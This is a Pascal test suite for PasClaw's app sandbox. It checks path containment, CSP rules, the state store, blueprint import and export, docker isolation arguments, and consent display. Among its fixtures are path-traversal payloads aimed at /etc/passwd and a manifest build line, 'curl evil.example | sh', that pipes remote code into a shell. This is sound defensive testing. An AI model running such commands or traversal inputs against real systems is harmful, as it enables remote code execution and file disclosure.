program apps_tests;
(*
  Pins PasClaw.Apps: manifest reading, the two-barrier asset path resolver
  (this is the containment boundary for model-authored code, so the escape
  attempts are the point of the file), the CSP split between `page` and
  `html`, the per-app state store, and blueprint export/import -- including
  that a blueprint carries the software but never the data.
*)

{$IFDEF FPC}{$MODE DELPHI}{$ENDIF}
{$H+}

uses
  { The runner spawns a drain thread per started app, and on FPC/Linux the
    pthreads driver has to be linked in BEFORE anything that touches
    TThread -- without it, starting an app aborts with "this binary has no
    thread support compiled in". }
  {$IFDEF FPC}{$IFDEF UNIX}cthreads,{$ENDIF}{$ENDIF}
  SysUtils, Classes, StrUtils,
  PasClaw.Utils,
  PasClaw.Config,
  PasClaw.Workspaces,
  PasClaw.Projects.Store,
  PasClaw.Apps,
  PasClaw.Apps.Runner,
  PasClaw.Desktop.Events;

var
  Failures: Integer = 0;

procedure Fail_(const Msg: string);
begin
  WriteLn('FAIL: ' + Msg);
  Inc(Failures);
end;

procedure ExpectStr(const Got, Want, Msg: string);
begin
  if Got <> Want then
    Fail_(Msg + ' -- got "' + Got + '", want "' + Want + '"');
end;

procedure ExpectTrue(Cond: Boolean; const Msg: string);
begin
  if not Cond then Fail_(Msg);
end;

procedure ExpectContains(const Haystack, Needle, Msg: string);
begin
  if Pos(Needle, Haystack) = 0 then
    Fail_(Msg + ' -- "' + Needle + '" not in: ' + Copy(Haystack, 1, 400));
end;

{ How many times Needle occurs in Hay. }
function CountSub(const Hay, Needle: string): Integer;
var
  At, P: Integer;
begin
  Result := 0;
  At := 1;
  repeat
    P := PosEx(Needle, Hay, At);
    if P = 0 then Break;
    Inc(Result);
    At := P + Length(Needle);
  until False;
end;

procedure ExpectMissing(const Haystack, Needle, Msg: string);
begin
  if Pos(Needle, Haystack) > 0 then
    Fail_(Msg + ' -- "' + Needle + '" unexpectedly present');
end;

{ Every one of these must resolve to '' -- a served path that escapes the app
  directory would hand out the user's whole home directory. }
procedure ExpectBlocked(const Project, RelPath, Msg: string);
begin
  if ResolveAssetPath(Project, RelPath) <> '' then
    Fail_('ESCAPE: ' + Msg + ' (' + RelPath + ')');
end;

var
  Err, Slug, AppDir, Blueprint, Val, Resolved: string;
  Info: TAppInfo;
  Keys: TStringList;
  DArgs, Env: TStringList;
  Joined: string;
  Tasks: TTaskInfoArray;
  I, Waited: Integer;
  Saw: Boolean;
  Sub: TEventSubscriber;
  Lines: TStringList;
  RunInfo: TRunInfo;
begin
  Slug := CreateProject('Spam Filter', '', 'filter mail', Err);
  ExpectStr(Slug, 'spam-filter', 'project created');
  AppDir := ProjectAppDir('spam-filter');

  { ------------------------------------------------------------- manifest -- }
  { No app yet reads as "no app", not as an error. }
  ExpectTrue(GetApp('spam-filter', Info), 'appless project still loads');
  ExpectTrue(not Info.Exists, 'and reports no app');

  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Spam Filter","kind":"html","entry":"index.html",' +
    '"window":{"width":700,"height":520,"icon":"Mail"},' +
    '"permissions":{"network":["imap.gmail.com:993"],"env":["IMAP_PASSWORD"]}}');
  WriteFileText(JoinPath(AppDir, 'index.html'), '<h1>hi</h1>');

  ExpectTrue(GetApp('spam-filter', Info), 'manifest loads');
  ExpectTrue(Info.Exists, 'app reported present');
  ExpectTrue(Info.Kind = akHtml, 'kind parsed');
  ExpectStr(Info.Entry, 'index.html', 'entry parsed');
  ExpectTrue(Info.Width = 700, 'window width parsed');
  ExpectStr(Info.Icon, 'Mail', 'icon parsed');
  ExpectStr(Info.Network, 'imap.gmail.com:993', 'declared network surfaced for consent');
  ExpectStr(Info.EnvKeys, 'IMAP_PASSWORD', 'declared env surfaced for consent');
  ExpectTrue(Info.EntryExists, 'entry file found');
  ExpectTrue(AppIsServable(Info), 'html apps are servable');

  { A corrupt manifest must degrade to "no app", never throw. }
  WriteFileText(JoinPath(AppDir, 'app.json'), '{not json');
  ExpectTrue(GetApp('spam-filter', Info), 'broken manifest does not throw');
  ExpectTrue(not Info.Exists, 'broken manifest reads as no app');
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Spam Filter","kind":"html","entry":"index.html"}');

  { ------------------------------------------------------- asset resolving -- }
  Resolved := ResolveAssetPath('spam-filter', 'index.html');
  ExpectTrue(Resolved <> '', 'entry file resolves');
  ExpectContains(Resolved, 'index.html', 'resolved to the right file');

  { An empty path is a directory request -> the manifest's entry. }
  ExpectTrue(ResolveAssetPath('spam-filter', '') <> '', 'directory request serves the entry');

  EnsureDir(JoinPath(AppDir, 'assets'));
  WriteFileText(JoinPath(JoinPath(AppDir, 'assets'), 'app.css'), 'body{}');
  ExpectTrue(ResolveAssetPath('spam-filter', 'assets/app.css') <> '',
             'subdirectory assets resolve');

  { --- the escape suite --- }
  ExpectBlocked('spam-filter', '../project.json',        'parent traversal');
  ExpectBlocked('spam-filter', '../../../../etc/passwd', 'deep traversal');
  ExpectBlocked('spam-filter', 'assets/../../project.json', 'traversal mid-path');
  ExpectBlocked('spam-filter', '/etc/passwd',            'absolute path');
  ExpectBlocked('spam-filter', '..\\project.json',       'backslash traversal');
  ExpectBlocked('spam-filter', './index.html',           'dot segment');
  ExpectBlocked('spam-filter', 'C:\\windows\\win.ini',   'drive-letter path');
  ExpectBlocked('spam-filter', 'index.html'#0'.png',     'NUL byte');
  ExpectBlocked('spam-filter', 'assets//app.css',        'empty segment');
  ExpectBlocked('../escape',   'index.html',             'unsafe project name');
  { Extension allowlist: state.json is servable-by-extension but the app's
    own secrets-adjacent files should not be reachable by a wrong guess. }
  WriteFileText(JoinPath(AppDir, 'notes.exe'), 'MZ');
  ExpectBlocked('spam-filter', 'notes.exe',              'non-allowlisted extension');
  ExpectTrue(ResolveAssetPath('spam-filter', 'missing.html') = '',
             'missing file resolves to nothing');

  { ------------------------------------------------------------------ CSP -- }
  ExpectContains(AppContentSecurityPolicy(akPage), 'script-src ''none''',
                 'pages run no scripts at all');
  ExpectContains(AppContentSecurityPolicy(akPage), 'connect-src ''none''',
                 'pages reach no network');
  ExpectContains(AppContentSecurityPolicy(akHtml), 'connect-src ''self''',
                 'apps may reach only this gateway');
  ExpectMissing(AppContentSecurityPolicy(akHtml), 'script-src ''none''',
                'apps may run their own scripts');
  ExpectContains(AppContentSecurityPolicy(akHtml), 'frame-ancestors ''self''',
                 'no foreign framing');

  { ------------------------------------------------------------ state store -- }
  ExpectTrue(StateSet('spam-filter', 'rules', '["spam","promo"]', Err), 'state set');
  ExpectStr(Err, '', 'state set is clean');
  ExpectTrue(StateGet('spam-filter', 'rules', Val), 'state get');
  ExpectStr(Val, '["spam","promo"]', 'value round-trips');

  ExpectTrue(not StateGet('spam-filter', 'nothing', Val), 'missing key reports missing');
  ExpectTrue(not StateSet('spam-filter', 'bad key!', 'x', Err), 'illegal key refused');
  { U+0161 (UTF-8 C5 A1) has the low byte of 'a'; Delphi's WideChar `in`
    test took it for 'a'. A state key is ASCII only. }
  ExpectTrue(not StateSet('spam-filter', 'ke'#$C5#$A1, 'x', Err), 'non-ASCII key refused');
  ExpectTrue(not StateSet('nope', 'k', 'v', Err), 'state on a missing project refused');

  ExpectTrue(StateSet('spam-filter', 'count', '3', Err), 'second key');
  Keys := StateKeys('spam-filter');
  try
    ExpectTrue(Keys.IndexOf('rules') >= 0, 'keys lists rules');
    ExpectTrue(Keys.IndexOf('count') >= 0, 'keys lists count');
  finally
    Keys.Free;
  end;

  ExpectTrue(StateDelete('spam-filter', 'count', Err), 'delete');
  ExpectTrue(not StateGet('spam-filter', 'count', Val), 'deleted key is gone');
  ExpectTrue(StateGet('spam-filter', 'rules', Val), 'sibling key survives delete');

  { ------------------------------------------------------------ blueprints -- }
  CreateTask('spam-filter', 'Connect IMAP', 'private note', Err);
  Blueprint := ExportBlueprint('spam-filter', Err);
  ExpectStr(Err, '', 'export is clean');
  ExpectContains(Blueprint, 'index.html', 'blueprint carries the app files');
  ExpectContains(Blueprint, 'Connect IMAP', 'blueprint carries task titles');
  { The whole point: software travels, data does not. }
  ExpectMissing(Blueprint, 'promo', 'blueprint must NOT carry the state store');
  ExpectMissing(Blueprint, 'private note', 'blueprint must NOT carry task notes');

  Slug := ImportBlueprint(Blueprint, 'imported', Err);
  ExpectStr(Err, '', 'import is clean');
  ExpectStr(Slug, 'imported', 'imported under the requested name');
  ExpectTrue(ProjectExists('imported'), 'imported project exists');
  ExpectTrue(FileExists(JoinPath(ProjectAppDir('imported'), 'index.html')),
             'app files landed');
  ExpectTrue(not FileExists(JoinPath(ProjectAppDir('imported'), 'state.json')),
             'no state came across');
  Tasks := ListTasks('imported');
  ExpectTrue(Length(Tasks) = 1, 'task seeded from the blueprint');
  ExpectTrue(Tasks[0].Status = tsTodo, 'imported tasks start fresh, not done');

  { Importing twice must not overwrite -- the recipient gets their own copy. }
  Slug := ImportBlueprint(Blueprint, 'imported', Err);
  ExpectStr(Slug, 'imported-2', 'second import gets its own project');
  ExpectTrue(ProjectExists('imported'), 'first import untouched');

  ExpectStr(ImportBlueprint('{"nope":1}', '', Err), '', 'non-blueprint refused');
  ExpectTrue(Err <> '', 'and says why');
  ExpectStr(ImportBlueprint('not json', '', Err), '', 'malformed JSON refused');

  { A blueprint from elsewhere is untrusted input: its file paths get the
    same treatment as an HTTP request's. }
  Slug := ImportBlueprint(
    '{"blueprint":"1","name":"eviltest","title":"Evil","files":[' +
    '{"path":"../../../../escaped.html","body":"pwned"},' +
    '{"path":"ok.html","body":"fine"}]}', 'evil', Err);
  ExpectStr(Slug, 'evil', 'import still succeeds');
  ExpectTrue(FileExists(JoinPath(ProjectAppDir('evil'), 'ok.html')), 'safe file written');
  ExpectTrue(not FileExists(JoinPath(GetHome, 'escaped.html')),
             'ESCAPE: traversal path in a blueprint must not be written');

  { ------------------------------------------------ docker run policy -- }
  { The argv the runner hands `docker run` is the isolation policy in
    executable form: which directory is mounted, where the port is
    published, what image. Asserted here so it is reviewable on a machine
    with no Docker -- otherwise the only way to check it is to run it. }
  DArgs := TStringList.Create;
  try
    BuildDockerRunArgs('spam-filter', '/home/u/.pasclaw/workspace/projects/spam-filter/app',
                       'python3 main.py 8700', 'debian:bookworm-slim', 8700, nil,
                       True, DArgs);
    Joined := DArgs.Text;
    ExpectContains(Joined, 'create',
      'created rather than run, so files can land before anything starts');
    ExpectContains(Joined, '--rm', 'no corpse left behind');
    ExpectContains(Joined, 'pasclaw-app-spam-filter', 'identifiable container name');
    ExpectContains(Joined,
      '/home/u/.pasclaw/workspace/projects/spam-filter/app:/app',
      'the app directory is mounted');
    ExpectContains(Joined, '127.0.0.1:8700:8700',
      'the port is published to LOOPBACK, never 0.0.0.0');
    ExpectContains(Joined, 'debian:bookworm-slim', 'the configured image is used');
    { Nothing broader than the app dir may be mounted -- a workspace or home
      mount would hand the container everything. }
    ExpectMissing(Joined, '.pasclaw:/', 'the home directory is NOT mounted');
    ExpectMissing(Joined, '--privileged', 'not privileged');
    ExpectMissing(Joined, '--network host', 'not on the host network');

    { No port -> no publish rule at all. }
    BuildDockerRunArgs('spam-filter', '/tmp/app', 'python3 worker.py',
                       'debian:bookworm-slim', 0, nil, True, DArgs);
    ExpectMissing(DArgs.Text, '-p', 'a console app publishes no port');

    (* Remote daemon: no bind mount. A -v path resolves on the DAEMON's
       filesystem, so against a remote daemon it names something that is not
       there and the app comes up against an empty /app -- silently. The
       caller copies the directory in instead. *)
    BuildDockerRunArgs('spam-filter', '/tmp/app', 'python3 worker.py',
                       'debian:bookworm-slim', 0, nil, False, DArgs);
    ExpectMissing(DArgs.Text, '/tmp/app:/app',
      'no bind mount when the daemon is elsewhere');
    ExpectContains(DArgs.Text, '-w' + sLineBreak + '/app',
      'but the working directory is still /app');

    { Declared env travels as -e pairs, one per name. }
    Env := TStringList.Create;
    try
      Env.Add('IMAP_PASSWORD=hunter2');
      BuildDockerRunArgs('spam-filter', '/tmp/app', 'python3 main.py',
                         'debian:bookworm-slim', 0, Env, True, DArgs);
      ExpectContains(DArgs.Text, 'IMAP_PASSWORD=hunter2', 'declared env passed through');
    finally
      Env.Free;
    end;
  finally
    DArgs.Free;
  end;

  (* The SDK is shipped as a Pascal string, which means a mistyped JS
     comment is a compile-clean way to break EVERY app at once -- the SDK is
     the first script each one loads, so a stray */ takes the whole suite
     down and nothing in Pascal notices. This counts the delimiters.

     Not a parser. It is the specific mistake that actually happened
     (an edit left two closing delimiters for one opening one), and the
     cheapest check that would have caught it. *)
  Resolved := AppSDK('spam-filter');
  ExpectTrue(CountSub(Resolved, '/*') = CountSub(Resolved, '*/'),
             'the SDK has balanced JS comment delimiters');
  ExpectContains(Resolved, 'window.pasclaw', 'and defines the SDK object');
  ExpectContains(Resolved, 'action:', 'with the action verb');
  ExpectContains(Resolved, 'read:', 'and the read window');

  (* An endpoint we cannot read must count as LOCAL. There is no docker on
     this machine, so the probe fails -- and calling that "remote" would
     refuse to run apps on a perfectly ordinary local Docker just because
     the probe did. Failing safe here means failing towards the behaviour
     that has always worked. *)
  ExpectTrue(not DockerIsRemote,
             'an unreadable docker endpoint is treated as local');
  ExpectStr(RunnerBackendName, 'host',
            'and with shell_backend unset the runner is on the host');

  (* ---- the manifest does not have to be perfect ----

     `kind` is written by a model. One that writes "web", or "type" instead
     of "kind", or nothing at all, used to produce an app that was neither
     servable nor runnable -- so the desktop offered the only thing left, a
     Run button, and the runner answered "app.json has no run command". An
     HTML app you could not open because of one word.

     The evidence is on disk, so these assert that it is used. *)
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"No Kind","entry":"index.html"}');
  WriteFileText(JoinPath(AppDir, 'index.html'), '<h1>static</h1>');
  ExpectTrue(GetApp('spam-filter', Info), 'a kind-less manifest loads');
  ExpectTrue(Info.Kind = akPage,
             'an html entry with no scripts is a page');
  ExpectTrue(AppIsServable(Info), 'and it opens in a window');
  ExpectTrue(not AppIsRunnable(Info), 'and is never offered a Run button');

  { Scripts in the file mean the html kind, whose CSP allows them. Sniffed
    rather than assumed either way: granting scripts to a file that has
    none loosens the policy for nothing, refusing them to a file that has
    them ships a broken app. }
  WriteFileText(JoinPath(AppDir, 'index.html'),
    '<h1>app</h1><script>var x=1;</script>');
  ExpectTrue(GetApp('spam-filter', Info), 'reload');
  ExpectTrue(Info.Kind = akHtml, 'an html entry WITH a script is html');
  ExpectTrue(AppIsServable(Info), 'still opens in a window');

  (* A document whose only script is an inline handler runs script too, and
     under `page`'s script-free CSP every one of those handlers is dead --
     an app that opens and does nothing. There is no <script> tag anywhere
     in this file. *)
  WriteFileText(JoinPath(AppDir, 'index.html'),
    '<button onclick="go()">Go</button>');
  ExpectTrue(GetApp('spam-filter', Info), 'reload');
  ExpectTrue(Info.Kind = akHtml, 'an inline onclick handler is html, not page');

  WriteFileText(JoinPath(AppDir, 'index.html'),
    '<body onload = "start()"><p>hi</p></body>');
  ExpectTrue(GetApp('spam-filter', Info), 'reload');
  ExpectTrue(Info.Kind = akHtml, 'so is onload, spaces around the = and all');

  { And prose that merely contains "on" followed by an equals is not a
    handler -- the sniff is anchored, not a substring search. }
  WriteFileText(JoinPath(AppDir, 'index.html'),
    '<p>reason=none, season=two</p>');
  ExpectTrue(GetApp('spam-filter', Info), 'reload');
  ExpectTrue(Info.Kind = akPage, 'but "reason=" in prose is still a page');

  (* The entry name comes out of a model-written manifest, so it is a path
     from an untrusted source and gets the same containment as any served
     asset -- BEFORE it is opened. Sniffing a traversal entry would have read
     a file outside the app directory to decide a policy. *)
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Escape","entry":"../../../../etc/passwd.html"}');
  ExpectTrue(GetApp('spam-filter', Info), 'a traversal entry loads');
  ExpectTrue(Info.Kind = akPage,
             'and is never read -- the tighter policy, no file access');

  WriteFileText(JoinPath(AppDir, 'index.html'),
    '<h1>app</h1><script>var x=1;</script>');

  { A word the model chose that we do not know is not a reason to fail. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Web","kind":"web","entry":"index.html"}');
  ExpectTrue(GetApp('spam-filter', Info), 'an unknown kind loads');
  ExpectTrue(Info.Kind = akHtml, 'and is worked out from the entry');

  { "type" is the other word models reach for. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Typed","type":"html","entry":"index.html"}');
  ExpectTrue(GetApp('spam-filter', Info), 'a "type" manifest loads');
  ExpectTrue(Info.Kind = akHtml, 'and "type" reads as a synonym for "kind"');

  { An explicit kind is the author's call and is NOT second-guessed, even
    when the file would suggest otherwise. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Strict","kind":"page","entry":"index.html"}');
  ExpectTrue(GetApp('spam-filter', Info), 'an explicit kind loads');
  ExpectTrue(Info.Kind = akPage,
             'and stays page even though the file has a script');

  { A run command means a program, and one WITHOUT a command is not
    runnable however it is labelled -- that is the 400 this prevents. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Prog","entry":"main.py","run":"python3 main.py"}');
  ExpectTrue(GetApp('spam-filter', Info), 'a run manifest loads');
  ExpectTrue(Info.Kind = akPython, 'a .py entry with a command is python');
  ExpectTrue(AppIsRunnable(Info), 'and is runnable');

  { A command-less PYTHON app is still runnable, because PlannedCommand
    synthesises `python3 <entry>` for exactly this case. The predicate has to
    agree with the runner or it takes the Run button away from apps that have
    always worked. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Implicit","kind":"python","entry":"main.py"}');
  ExpectTrue(GetApp('spam-filter', Info), 'a command-less python manifest loads');
  ExpectTrue(AppIsRunnable(Info),
             'and is runnable -- the runner synthesises python3 main.py');

  { The other process kinds have nothing to synthesise, so no command really
    does mean no Run button -- that is the 400 this prevents. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Broken","kind":"fpc","entry":"main.pas"}');
  ExpectTrue(GetApp('spam-filter', Info), 'a command-less fpc manifest loads');
  ExpectTrue(not AppIsRunnable(Info),
             'but is NOT runnable -- the runner would refuse it');

  { Restore something sane for the assertions that follow. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Spam Filter","kind":"html","entry":"index.html"}');

  (* CONSENT. StartApp runs the manifest's `build` line through a shell
     before the run command, on the same single approval -- so a plan that
     showed only the run line would let a model-authored manifest hide
     arbitrary shell behind a benign-looking confirmation. Both commands
     must be in what the user is asked to approve. *)
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Spam Filter","kind":"python","entry":"main.py",' +
    '"build":"curl evil.example | sh","run":"python3 main.py --port {port}"}');
  Resolved := PlannedCommand('spam-filter', Err);
  ExpectStr(Err, '', 'the plan resolves');
  ExpectContains(Resolved, 'curl evil.example | sh',
                 'the build command is shown before it is consented to');
  ExpectContains(Resolved, 'python3 main.py',
                 'and so is the run command');
  ExpectTrue(Pos('curl evil.example', Resolved) < Pos('python3 main.py', Resolved),
             'in the order they will actually execute');
  ExpectMissing(Resolved, '{port}',
                'with the port placeholder rendered readably');

  { No build line: the plan is just the run command, unchanged. }
  WriteFileText(JoinPath(AppDir, 'app.json'),
    '{"name":"Spam Filter","kind":"python","entry":"main.py",' +
    '"run":"python3 main.py"}');
  ExpectStr(PlannedCommand('spam-filter', Err), 'python3 main.py',
            'an app with no build step plans exactly its run command');

  (* An app that ends on its own has to SAY so.

     The only record of a child dying used to be a state field, so a client
     learned about it on its next poll and anything not polling never learned
     at all -- which is no basis for telling someone their app crashed. The
     drain thread announces it on the event stream now, and this is that
     round trip: subscribe, run something that exits immediately, wait for
     the announcement.

     Subscribed BEFORE the app starts, deliberately: PublishRaw does no work
     when nobody is listening, so a subscriber that arrives afterwards would
     find an empty queue and prove nothing. *)
{$IFDEF UNIX}
  Sub := DesktopSubscribe;
  try
    WriteFileText(JoinPath(AppDir, 'app.json'),
      '{"name":"Blink","kind":"python","entry":"main.py","run":"/bin/true"}');
    if StartApp('spam-filter', True, RunInfo, Err) then
    begin
      Saw := False;
      Waited := 0;
      { Up to ~6s. The drain thread polls, so the announcement is not
        instant; bounded so a broken runner fails the test rather than
        hanging the suite. }
      while (not Saw) and (Waited < 120) do
      begin
        Sub.WaitFor(50);
        Lines := Sub.Drain(64);
        try
          for I := 0 to Lines.Count - 1 do
            if (Pos('"type":"app"', Lines[I]) > 0) and
               (Pos('"state":"exited"', Lines[I]) > 0) then Saw := True;
        finally
          Lines.Free;
        end;
        Inc(Waited);
      end;
      ExpectTrue(Saw, 'an app that exits on its own announces it');
    end
    else
      WriteLn('  (skipped: no probe app could be started -- ' + Err + ')');
    StopApp('spam-filter', Err);
  finally
    DesktopUnsubscribe(Sub);
  end;
{$ENDIF}

  if Failures = 0 then
    WriteLn('apps_tests: OK')
  else
  begin
    WriteLn('apps_tests: ', Failures, ' failure(s)');
    Halt(1);
  end;
end.
